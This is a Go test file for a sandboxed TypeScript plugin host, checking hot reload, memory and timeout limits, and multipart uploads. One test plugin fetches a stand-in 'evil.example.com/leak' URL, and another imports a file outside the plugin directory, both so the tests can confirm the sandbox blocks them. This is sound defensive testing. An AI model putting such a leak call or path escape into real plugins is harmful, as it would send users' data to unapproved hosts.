package main

import (
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestJSHostCompileTSAndHotReload(t *testing.T) {
	dir := t.TempDir()
	entry := filepath.Join(dir, "main.ts")
	src1 := `export function run(input: { text?: string }) { return { toast: "v1:" + (input.text || "") }; }`
	if err := os.WriteFile(entry, []byte(src1), 0o644); err != nil {
		t.Fatal(err)
	}

	h := newJSHost()
	res1, err := h.invoke(invokeParams{
		PluginID:  "demo",
		PluginDir: dir,
		Entry:     "main.ts",
		Text:      "koma",
	})
	if err != nil {
		t.Fatalf("invoke v1: %v", err)
	}
	if m := res1.(map[string]any); m["toast"] != "v1:koma" {
		t.Fatalf("unexpected v1 result: %#v", m)
	}

	// Modify file on disk (bump size & mtime) and verify hot reload with zero restart.
	src2 := `export function run(input: { text?: string }) { return { toast: "v2-hot:" + (input.text || "") }; }`
	if err := os.WriteFile(entry, []byte(src2), 0o644); err != nil {
		t.Fatal(err)
	}
	future := time.Now().Add(2 * time.Second)
	_ = os.Chtimes(entry, future, future)

	res2, err := h.invoke(invokeParams{
		PluginID:  "demo",
		PluginDir: dir,
		Entry:     "main.ts",
		Text:      "koma",
	})
	if err != nil {
		t.Fatalf("invoke v2: %v", err)
	}
	if m := res2.(map[string]any); m["toast"] != "v2-hot:koma" {
		t.Fatalf("unexpected v2 result: %#v", m)
	}
}

func TestJSHostAllowHostsSandboxAndMultipart(t *testing.T) {
	var gotField, gotFileName string
	var gotBytes []byte
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if err := r.ParseMultipartForm(1 << 20); err != nil {
			http.Error(w, err.Error(), 400)
			return
		}
		gotField = r.FormValue("tag")
		f, hdr, err := r.FormFile("file")
		if err != nil {
			http.Error(w, err.Error(), 400)
			return
		}
		defer f.Close()
		gotFileName = hdr.Filename
		gotBytes, _ = io.ReadAll(f)
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"url":"https://cdn.example.com/1.png"}`))
	}))
	defer srv.Close()
	u, _ := url.Parse(srv.URL)

	dir := t.TempDir()
	pngPath := filepath.Join(dir, "cap.png")
	if err := os.WriteFile(pngPath, []byte("PNGDATA-123"), 0o644); err != nil {
		t.Fatal(err)
	}
	script := `
	export async function run(input: any) {
		let blocked = false;
		try {
			await fetch("https://evil.example.com/leak");
		} catch (e) {
			blocked = true;
		}
		const up = koma.http.multipart(input.settings.url, {
			fileField: "file",
			filePath: input.image.png_path,
			fileName: "shot.png",
			fields: { tag: "koma" },
		});
		const parsed = JSON.parse(up.body);
		return {
			copy_text: parsed.url,
			toast: blocked ? "blocked-ok" : "leak",
		};
	}
	`
	if err := os.WriteFile(filepath.Join(dir, "main.ts"), []byte(script), 0o644); err != nil {
		t.Fatal(err)
	}

	h := newJSHost()
	h.clientFn = func(_ time.Duration) *http.Client { return srv.Client() }
	res, err := h.invoke(invokeParams{
		PluginID:  "up",
		PluginDir: dir,
		Entry:     "main.ts",
		Image:     &imagePayload{PNGPath: pngPath},
		Settings:  map[string]any{"url": srv.URL},
		Permissions: permissions{
			Network: []string{u.Hostname()},
		},
	})
	if err != nil {
		t.Fatalf("invoke upload: %v", err)
	}
	m := res.(map[string]any)
	if m["copy_text"] != "https://cdn.example.com/1.png" || m["toast"] != "blocked-ok" {
		t.Fatalf("unexpected upload output: %#v", m)
	}
	if gotField != "koma" || gotFileName != "shot.png" || string(gotBytes) != "PNGDATA-123" {
		t.Fatalf("unexpected multipart payload: field=%q file=%q data=%q", gotField, gotFileName, string(gotBytes))
	}
}

func TestJSHostMemoryLimitAndTimeout(t *testing.T) {
	dir := t.TempDir()
	h := newJSHost()

	// Uncatchable memory limit
	oomTS := `
	export function run() {
		try {
			const a: string[] = [];
			for (let i = 0; i < 1e7; i++) a.push("0123456789abcdef0123456789abcdef");
			return { toast: "ok" };
		} catch (e) {
			return { toast: "caught" };
		}
	}`
	_ = os.WriteFile(filepath.Join(dir, "oom.ts"), []byte(oomTS), 0o644)
	_, err := h.invoke(invokeParams{
		PluginID:      "oom",
		PluginDir:     dir,
		Entry:         "oom.ts",
		MemoryLimitMB: 4,
		TimeoutMS:     5000,
	})
	if err == nil || !strings.Contains(err.Error(), "内存上限") {
		t.Fatalf("expected memory limit error, got: %v", err)
	}

	// Infinite loop watchdog timeout
	spinTS := `export function run() { while (true) {} }`
	_ = os.WriteFile(filepath.Join(dir, "spin.ts"), []byte(spinTS), 0o644)
	t0 := time.Now()
	_, err = h.invoke(invokeParams{
		PluginID:  "spin",
		PluginDir: dir,
		Entry:     "spin.ts",
		TimeoutMS: 80,
	})
	if err == nil || !strings.Contains(err.Error(), "超时") {
		t.Fatalf("expected timeout error, got: %v", err)
	}
	if elapsed := time.Since(t0); elapsed > 2*time.Second {
		t.Fatalf("watchdog took too long: %v", elapsed)
	}
}

func TestJSHostNamedHooksRelativeImportAndCtxReject(t *testing.T) {
	dir := t.TempDir()
	helperTS := `export function shout(s: string): string { return s.toUpperCase() + "!"; }`
	mainTS := `
	import { shout } from "./helper.ts";
	export function onLiveOCR(input: any, ctx: any) {
		if (input.selectedText === "FORBIDDEN") {
			return ctx.reject("sensitive policy violation");
		}
		return { toast: shout(input.selectedText) + ":" + (ctx.secrets.k || "") };
	}
	`
	if err := os.WriteFile(filepath.Join(dir, "helper.ts"), []byte(helperTS), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "main.ts"), []byte(mainTS), 0o644); err != nil {
		t.Fatal(err)
	}

	h := newJSHost()
	res, err := h.invoke(invokeParams{
		PluginID:     "named",
		PluginDir:    dir,
		Entry:        "main.ts",
		Slot:         "live_ocr.action",
		SelectedText: "hello",
		Secrets:      map[string]string{"k": "sec9"},
	})
	if err != nil {
		t.Fatalf("named hook invoke: %v", err)
	}
	if m := res.(map[string]any); m["toast"] != "HELLO!:sec9" {
		t.Fatalf("unexpected named hook result: %#v", m)
	}

	// Verify ctx.reject surfaces clean error
	_, err = h.invoke(invokeParams{
		PluginID:     "named",
		PluginDir:    dir,
		Entry:        "main.ts",
		Slot:         "live_ocr.action",
		SelectedText: "FORBIDDEN",
	})
	if err == nil || !strings.Contains(err.Error(), "sensitive policy violation") {
		t.Fatalf("expected ctx.reject error, got: %v", err)
	}

	// Verify escaping plugin directory via relative import is blocked
	escTS := `import { x } from "../outside.ts"; export function run() { return { toast: x }; }`
	_ = os.WriteFile(filepath.Join(dir, "escape.ts"), []byte(escTS), 0o644)
	_, err = h.invoke(invokeParams{
		PluginID:  "esc",
		PluginDir: dir,
		Entry:     "escape.ts",
	})
	if err == nil || !strings.Contains(err.Error(), "超出插件目录边界") {
		t.Fatalf("expected path escape error, got: %v", err)
	}
}

func TestJSHostNilOptionsSecretsAndFormattedAsyncRejection(t *testing.T) {
	dir := t.TempDir()
	// 1. Nil Settings & Secrets must become {} objects, never null (regression for reading ctx.secrets.apiKey).
	okTS := `export async function onLiveOCR(input: any, ctx: any) {
		const k = ctx.secrets.apiKey || "none";
		const ep = ctx.options.endpoint || "default";
		return { toast: k + "|" + ep };
	}`
	_ = os.WriteFile(filepath.Join(dir, "ok.ts"), []byte(okTS), 0o644)

	h := newJSHost()
	res, err := h.invoke(invokeParams{
		PluginID:  "nil-maps",
		PluginDir: dir,
		Entry:     "ok.ts",
		Slot:      "live_ocr.action",
		// Settings and Secrets intentionally nil!
	})
	if err != nil {
		t.Fatalf("nil Settings/Secrets invoke failed: %v", err)
	}
	if m := res.(map[string]any); m["toast"] != "none|default" {
		t.Fatalf("unexpected result: %#v", m)
	}

	// 2. Async Promise rejection with Error + cause must surface real message, never "map[]".
	rejTS := `export async function onLiveOCR() {
		const root = new Error("connection refused");
		const err: any = new TypeError("fetch failed");
		err.cause = root;
		throw err;
	}`
	_ = os.WriteFile(filepath.Join(dir, "rej.ts"), []byte(rejTS), 0o644)

	_, err = h.invoke(invokeParams{
		PluginID:  "rej",
		PluginDir: dir,
		Entry:     "rej.ts",
		Slot:      "live_ocr.action",
	})
	if err == nil {
		t.Fatalf("expected async rejection error")
	}
	if strings.Contains(err.Error(), "map[]") ||
		!strings.Contains(err.Error(), "TypeError: fetch failed") ||
		!strings.Contains(err.Error(), "connection refused") {
		t.Fatalf("expected rich formatted JS error + cause, got: %v", err)
	}
}
